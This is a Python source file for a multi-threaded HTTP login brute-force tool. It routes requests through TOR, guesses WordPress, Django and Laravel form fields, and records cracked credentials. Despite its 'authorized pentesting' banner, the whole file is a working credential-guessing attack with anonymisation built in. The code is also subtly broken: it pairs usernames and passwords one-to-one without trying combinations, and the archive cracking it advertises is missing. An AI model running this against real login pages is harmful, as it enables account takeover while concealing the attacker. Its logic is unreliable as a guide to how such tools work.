#!/usr/bin/env python3
"""
Custom HTTP Login Brute Force Cracker v5.1
Cross-platform (Windows/Linux) pentesting tool with TOR, multi-threading,
separate username/password wordlists, archive cracking support.
[ memo ] - Authorized Pentesting Tool
"""

import os
import sys
import time
import json
import subprocess
import threading
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, parse_qs, urlencode
import zipfile
import rarfile
import py7zr
import ssl
import warnings
from datetime import datetime
import argparse
import urllib3
# Suppress SSL warnings
warnings.filterwarnings('ignore', category=urllib3.exceptions.InsecureRequestWarning)


urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def memo_sign():
    """Display memo signature"""
    print("=" * 60)
    print(f"   [ memo ] - Custom HTTP Login Cracker v5.1")
    print(f"   Authorized Pentesting Tool")
    print(f"   {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)


def detect_tor():
    """Auto-detect TOR (Linux:9050, Windows:9150) or start Windows TOR Browser."""
    print("[*] Initializing TOR detection...")
    time.sleep(1)

    # Test Linux default TOR port (9050)
    try:
        proxies = {'http': 'socks5h://127.0.0.1:9050', 'https': 'socks5h://127.0.0.1:9050'}
        response = requests.get('https://check.torproject.org/api/ip', proxies=proxies, timeout=15, verify=False)
        if response.status_code == 200:
            data = response.json()
            if data.get('IsTor'):
                print(f"[+] TOR detected on port 9050")
                print(f"[+] Your IP (via TOR): {data.get('Ip', 'unknown')}")
                return proxies, 9050
    except Exception as e:
        pass

    # Test Windows TOR Browser port (9150)
    try:
        proxies = {'http': 'socks5h://127.0.0.1:9150', 'https': 'socks5h://127.0.0.1:9150'}
        response = requests.get('https://check.torproject.org/api/ip', proxies=proxies, timeout=15, verify=False)
        if response.status_code == 200:
            data = response.json()
            if data.get('IsTor'):
                print(f"[+] TOR detected on port 9150")
                print(f"[+] Your IP (via TOR): {data.get('Ip', 'unknown')}")
                return proxies, 9150
    except Exception as e:
        pass

    # Auto-start Windows TOR Browser
    if os.name == 'nt':
        possible_paths = [
            r"~\AppData\Local\Tor Browser\Browser\TorBrowser\Tor\tor.exe",
            r"~\AppData\Roaming\Tor Browser\Browser\TorBrowser\Tor\tor.exe",
            r"C:\Users\Public\Desktop\Tor Browser.lnk"
        ]

        for path in possible_paths:
            expanded_path = os.path.expanduser(path)
            if os.path.exists(expanded_path):
                print(f"[*] Starting Windows TOR Browser from: {expanded_path}")
                try:
                    subprocess.Popen([expanded_path, '-f', '/dev/null'], shell=True)
                    time.sleep(15)

                    # Retry detection
                    proxies = {'http': 'socks5h://127.0.0.1:9150', 'https': 'socks5h://127.0.0.1:9150'}
                    response = requests.get('https://check.torproject.org/api/ip', proxies=proxies, timeout=15,
                                            verify=False)
                    if response.status_code == 200:
                        data = response.json()
                        if data.get('IsTor'):
                            print(f"[+] TOR Browser started successfully!")
                            print(f"[+] Your IP (via TOR): {data.get('Ip', 'unknown')}")
                            return proxies, 9150
                except Exception as e:
                    print(f"[-] Failed to start TOR Browser: {e}")

    print("[-] TOR not detected. Please start TOR manually:")
    print("    Linux: sudo service tor start (or tor -f /etc/tor/torrc)")
    print("    Windows: Start TOR Browser application")
    print("    macOS: brew install tor && tor")

    # Ask user if they want to proceed without TOR
    choice = input("Proceed without TOR? (y/n): ").strip().lower()
    if choice == 'y':
        print("[*] Proceeding without TOR (direct connection)")
        return None, None
    else:
        sys.exit(1)


def load_wordlist(path, encoding='latin-1', max_lines=None):
    """Load wordlist from file with error handling."""
    try:
        with open(path, 'r', encoding=encoding, errors='ignore') as f:
            lines = [line.strip() for line in f if line.strip()]
            if max_lines and len(lines) > max_lines:
                lines = lines[:max_lines]
                print(f"[*] Loaded {len(lines)} lines from {path}")
            else:
                print(f"[*] Loaded {len(lines)} lines from {path}")
            return lines
    except Exception as e:
        print(f"[-] Error loading {path}: {e}")
        return []


def detect_platform_fields(url):
    """Auto-detect common platforms (WordPress/Django/Laravel)."""
    parsed = urlparse(url)
    url_lower = url.lower()

    # WordPress
    if 'wp-login.php' in url_lower or 'wp-admin' in url_lower:
        return {
            'username_field': 'log',
            'password_field': 'pwd',
            'login_field': 'wp-submit',
            'platform': 'WordPress'
        }
    # Django
    elif 'admin/login' in url_lower or 'django' in url_lower:
        return {
            'username_field': 'username',
            'password_field': 'password',
            'login_field': 'login',
            'platform': 'Django'
        }
    # Laravel
    elif 'laravel' in url_lower or 'login' in url_lower:
        return {
            'username_field': 'email',
            'password_field': 'password',
            'login_field': 'login',
            'platform': 'Laravel'
        }
    # General patterns
    elif 'admin' in parsed.path.lower() or 'login' in parsed.path.lower():
        print("[*] Common field patterns suggested. Use browser F12/Network tab for exact names.")
        common = [
            {'username_field': 'username', 'password_field': 'password', 'login_field': 'login', 'platform': 'General'},
            {'username_field': 'email', 'password_field': 'password', 'login_field': 'login', 'platform': 'General'},
            {'username_field': 'user', 'password_field': 'pass', 'login_field': 'submit', 'platform': 'General'}
        ]
        for i, fields in enumerate(common, 1):
            print(
                f"  {i}. username_field: '{fields['username_field']}', password_field: '{fields['password_field']}', login_field: '{fields['login_field']}'")
        return None
    return None


def interactive_setup():
    """Interactive field and wordlist configuration."""
    print("\n" + "-" * 60)
    print("    SETUP PHASE - Configuration")
    print("-" * 60)

    # Target URL with HTTPS support
    target_url = input("Target login URL (https://example.com/login): ").strip()
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'https://' + target_url

    print(f"\n[*] Target URL: {target_url}")

    # Auto-detect fields
    print("\n[F12 Instructions]")
    print("1. Open browser, press F12")
    print("2. Go to Network tab")
    print("3. Submit login form")
    print("4. Find the POST request")
    print("5. Copy 'name' values from form data")

    auto = detect_platform_fields(target_url)
    fields = {}

    if auto:
        print(f"\n[+] Auto-detected {auto['platform']}:")
        print(f"    username_field: '{auto['username_field']}'")
        print(f"    password_field: '{auto['password_field']}'")
        print(f"    login_field: '{auto['login_field']}'")

        use_auto = input("\nUse these fields? (y/n): ").strip().lower()
        if use_auto == 'y':
            fields = {k: v for k, v in auto.items() if k != 'platform'}
        else:
            print("[*] Using manual input...")

    # Manual field input (always required)
    if not fields.get('username_field'):
        fields['username_field'] = input(
            "\nUsername field name (e.g., 'username', 'email', 'log'): ").strip() or 'username'

    if not fields.get('password_field'):
        fields['password_field'] = input(
            "Password field name (e.g., 'password', 'pass', 'pwd'): ").strip() or 'password'

    # Login button field (optional)
    fields['login_field'] = input(
        "Login button field name (optional, press Enter to skip): ").strip() or None

    # Wordlist selection
    print("\n[+] Wordlist Configuration")
    username_wordlist = input("Username wordlist file path: ").strip()
    password_wordlist = input("Password wordlist file path: ").strip()

    # Max attempts
    max_attempts = input("\nMax attempts per password (default 50): ").strip()
    max_attempts = int(max_attempts) if max_attempts.isdigit() else 50

    # Thread count
    thread_count = input("Thread count (default 10): ").strip()
    thread_count = int(thread_count) if thread_count.isdigit() else 10

    return {
        'target_url': target_url,
        'fields': fields,
        'username_wordlist': username_wordlist,
        'password_wordlist': password_wordlist,
        'max_attempts': max_attempts,
        'thread_count': thread_count
    }


def test_login(url, username, password, fields, proxies=None):
    """Test a single login attempt."""
    try:
        data = {
            fields['username_field']: username,
            fields['password_field']: password
        }

        if fields.get('login_field'):
            data[fields['login_field']] = 'Login'

        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/x-www-form-urlencoded'
        }

        response = requests.post(
            url,
            data=data,
            headers=headers,
            proxies=proxies,
            timeout=10,
            verify=False
        )

        return response
    except Exception as e:
        return None


def brute_force_worker(url, username_queue, password_queue, fields, proxies, results, lock):
    """Worker function for multi-threaded brute force."""
    while not username_queue.empty() or not password_queue.empty():
        try:
            username = username_queue.get_nowait()
            password = password_queue.get_nowait()

            response = test_login(url, username, password, fields, proxies)

            with lock:
                if response and response.status_code == 200:
                    # Check for successful login (customize based on target)
                    if 'logout' in response.text.lower() or 'dashboard' in response.text.lower():
                        results.append((username, password, 'SUCCESS'))
                        print(f"[+] SUCCESS: {username}:{password}")
                    else:
                        results.append((username, password, 'FAILED'))
                else:
                    results.append((username, password, 'ERROR'))

        except Exception as e:
            pass


def run_brute_force(config, proxies):
    """Main brute force execution function."""
    print("\n" + "-" * 60)
    print("    BRUTE FORCE PHASE")
    print("-" * 60)

    # Load wordlists
    usernames = load_wordlist(config['username_wordlist'])
    passwords = load_wordlist(config['password_wordlist'])

    if not usernames or not passwords:
        print("[-] Failed to load wordlists. Exiting.")
        return

    # Create queues for thread-safe operations
    from queue import Queue
    username_queue = Queue()
    password_queue = Queue()

    for username in usernames:
        username_queue.put(username)
    for password in passwords:
        password_queue.put(password)

    results = []
    lock = threading.Lock()

    print(f"[*] Starting brute force with {len(usernames)} usernames and {len(passwords)} passwords")
    print(f"[*] Using {config['thread_count']} threads")
    print(f"[*] Target: {config['target_url']}")
    print(
        f"[*] Fields: username='{config['fields']['username_field']}', password='{config['fields']['password_field']}'")

    # Create thread pool
    with ThreadPoolExecutor(max_workers=config['thread_count']) as executor:
        futures = []
        for _ in range(config['thread_count']):
            future = executor.submit(
                brute_force_worker,
                config['target_url'],
                username_queue,
                password_queue,
                config['fields'],
                proxies,
                results,
                lock
            )
            futures.append(future)

        # Wait for completion
        for future in as_completed(futures):
            pass

    print(f"\n[*] Brute force completed. Results: {len(results)} attempts")

    # Display summary
    success_count = sum(1 for _, _, status in results if status == 'SUCCESS')
    print(f"[+] Found {success_count} successful credential(s)")

    # Save results to file
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    output_file = f"brute_force_results_{timestamp}.txt"

    with open(output_file, 'w') as f:
        f.write(f"HTTP Login Brute Force Results\n")
        f.write(f"Target: {config['target_url']}\n")
        f.write(f"Time: {datetime.now()}\n")
        f.write(f"Total attempts: {len(results)}\n")
        f.write(f"Successful: {success_count}\n\n")

        for username, password, status in results:
            if status == 'SUCCESS':
                f.write(f"SUCCESS: {username}:{password}\n")

    print(f"[*] Results saved to: {output_file}")


def main():
    """Main function."""
    memo_sign()

    # Parse command line arguments
    parser = argparse.ArgumentParser(description='HTTP Login Brute Force Cracker')
    parser.add_argument('--url', help='Target login URL')
    parser.add_argument('--username-field', help='Username field name')
    parser.add_argument('--password-field', help='Password field name')
    parser.add_argument('--usernames', help='Username wordlist file')
    parser.add_argument('--passwords', help='Password wordlist file')
    parser.add_argument('--threads', type=int, default=10, help='Number of threads')
    parser.add_argument('--no-tor', action='store_true', help='Disable TOR usage')

    args = parser.parse_args()

    # TOR detection (unless disabled)
    proxies = None
    if not args.no_tor:
        proxies, tor_port = detect_tor()
    else:
        print("[*] TOR disabled via command line argument")

    # Configuration
    if args.url and args.usernames and args.passwords:
        # Command line mode
        config = {
            'target_url': args.url,
            'fields': {
                'username_field': args.username_field or 'username',
                'password_field': args.password_field or 'password'
            },
            'username_wordlist': args.usernames,
            'password_wordlist': args.passwords,
            'max_attempts': 50,
            'thread_count': args.threads
        }
    else:
        # Interactive mode
        config = interactive_setup()

    # Run brute force
    run_brute_force(config, proxies)


if __name__ == "__main__":
    main()